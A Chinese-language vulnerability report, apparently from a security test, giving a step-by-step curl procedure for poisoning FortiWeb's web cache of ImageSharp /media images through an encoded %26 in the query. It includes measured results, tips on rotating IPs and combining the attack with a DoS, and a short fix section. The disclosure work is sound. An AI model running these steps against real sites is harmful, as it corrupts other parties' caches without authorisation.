# FortiWeb Web Cache 键归一化 ≠ 源站 query 解析 → /media 图片缓存投毒

## 原理

同一 URL，两层对 query 的理解不同：

| 层 | 解析口径 | `?width=317%26rmode=crop` 的结果 |
|----|----------|----------------------------------|
| FortiWeb Web Cache | 先 URL 解码**整个请求行**再取缓存键 | 解码成 `?width=317&rmode=crop`，`%26` 变分隔符，键 = 规范形态 |
| 源站 ImageSharp.Web | 按原始 query 解析，`%26` 留在值内 | `width` 的值是字符串 `317&rmode=crop`，转 int 失败 → **回退原图** |

于是：一次「非法参数」请求产生的是**未处理原图**，却以**合法参数的键**落进缓存。
受害者请求正常图片 URL 时，拿到的是尺寸/画质不对的原图（本例 70423B/398x234，而正常应为 47281B/318x186）。

## 前置条件

1. 前置 FortiWeb 且 Web Cache 启用 —— 命中响应带
   `X-Fwb-Webcache: <hash>:<hash>:<hash>`，未命中则无该头。
2. 源站有按需图片处理（`/media/<hash>/<file>.png?width=N&rmode=crop`），
   且参数非法时**回退原图**（200 + 原图字节），而非 400/404。
3. 目标缓存键尚不存在：冷图片、没被请求过的 width 值、或条目被驱逐之后。
4. 完全匿名，无需 Cookie/Token。

## 变量

```bash
B=https://<TARGET>                       # 前置 FortiWeb 的站点
M=/media/<hash>/<file>.png               # 页面上真实存在的图片路径
N1=317                                   # 冷键：从未被请求过的 width
N2=318                                   # 对照键
```

## 步骤

### 0) 指纹：确认缓存层在工作

```bash
curl -sk --noproxy '*' -D- -o ctrl.bin "$B$M?width=$N2&rmode=crop" | head -20
```

期望 `HTTP/1.1 200`、`Content-Type: image/png`、`Content-Length` 接近处理图大小，
且响应头出现 `X-Fwb-Webcache:`。没有这个头 → 该节点没走 FortiWeb 缓存，换节点或换目标。
注意：这一发会把 `width=$N2` 的键**预热成正确内容**，所以 N2 只当对照，不要拿它投毒。

### 1) 投毒：先打编码形态（顺序不能反）

```bash
curl -sk --noproxy '*' -D- -o p1.bin "$B$M?width=$N1%26rmode=crop"
```

期望：
- `HTTP/1.1 200`
- **无** `X-Fwb-Webcache`（首次未命中）
- `Content-Length` = 原图大小（例如 70423）

此时 FortiWeb 已把这份原图以 `width=$N1&rmode=crop` 为键写入缓存。

### 2) 验证：再请求规范形态

```bash
curl -sk --noproxy '*' -D- -o p2.bin "$B$M?width=$N1&rmode=crop"
```

期望：
- `HTTP/1.1 200`
- **有** `X-Fwb-Webcache: <a>:<b>:<c>`（命中）
- `Content-Length` 与第 1 步**完全一致**（仍为原图）
- 可能带 `Cache-Control: max-age=...`（剩余 TTL，本例 7 天量级）

### 3) 对照：未污染键返回真正的处理图

```bash
curl -sk --noproxy '*' -D- -o p3.bin "$B$M?width=$N2&rmode=crop"
```

期望 `Content-Length` 明显更小（如 47281），像素尺寸 = 请求宽度。

### 4) 尺寸/字节比对

```bash
pngdim(){ python3 - "$1" <<'PY'
import sys,struct
d=open(sys.argv[1],'rb').read(33); print(struct.unpack('>II', d[16:24]))
PY
}
ls -l p1.bin p2.bin p3.bin
pngdim p1.bin; pngdim p2.bin; pngdim p3.bin
```

判据：`p1 == p2`（字节级）且 `p2 != p3`，`p3` 的宽度等于请求值。

## 实测样例（匿名，两轮同型）

| 请求 | 结果 |
|------|------|
| `?width=317%26rmode=crop` | 200 / 70423B / 无 X-Fwb（源站回退原图 398x234） |
| `?width=317&rmode=crop` | 200 / 70423B / **X-Fwb-Webcache: 838583076538872427:78359075914075b89d46bd87a065ea16:4ac02a0e21c82d2c17b32f36ef3fa67d** |
| `?width=318&rmode=crop`（对照） | 200 / 47281B / PNG 318x186 |
| `?width=312%26rmode=crop` → `?width=312&rmode=crop` | 70423B → 70423B + X-Fwb-Webcache `...:55d76434d6d047087f5c354900081670`（同型复现） |
| `?width=313&rmode=crop`（对照） | 46329B / 313x184 |

## 覆盖限制（阴性结论，必读）

已存在的缓存条目**不会**被覆盖：

```text
?width=318%26rmode=crop + Cache-Control: no-cache  → 源站 200 / 70423
?width=318&rmode=crop                              → 仍 47281（同键命中已存的正确处理图）
```

即投毒只在「冷键」窗口内生效。不要用已预热过的键来否定整个漏洞；
反过来，评估影响面时要按「新图、新 width 值、驱逐后」估算，TTL 越长影响越久。

## 失败排查

- **拿到代理页/长度异常**：本机挂代理，必须 `--noproxy '*'`。
- **第 2 步返回处理图**：① 顺序反了（键已被预热成正确内容）→ 换 N1 或换图；
  ② FortiWeb 未解码 query（按原始编码入键）→ 该站点无此缺陷。
- **第 1 步就 400/404**：源站对非法参数不回落原图，缺少可投毒内容。
- **只有部分请求命中**：缓存多节点，键确定但条目状态按节点不同；换出口 IP/重复冷键
  可提高覆盖，注意限速。
- **图不处理**：确认是 ImageSharp 系（`Etag` 随 width 变化、处理图尺寸随参数变化），
  否则可能根本不走图片处理链。

## 影响与利用面

- 对首页大量带参 `/media` 图片 URL 做持久内容替换（尺寸/裁剪/画质错误）；
- 可造成页面布局错乱、首屏大图变原图（流量放大）、营销/车型图展示错误；
- 与 ImageSharp 放大类 DoS 组合时，先投毒可让后续请求命中缓存、掩盖源站负载表现。

## 修复建议

在 FortiWeb 侧让缓存键与源站保持一致：query 入键时保留原始编码（不解码 `%26`/`%3D`），
或对 `%` 编码的 query 直接不缓存；源站侧对非法 width 返回 400 而不是回退原图。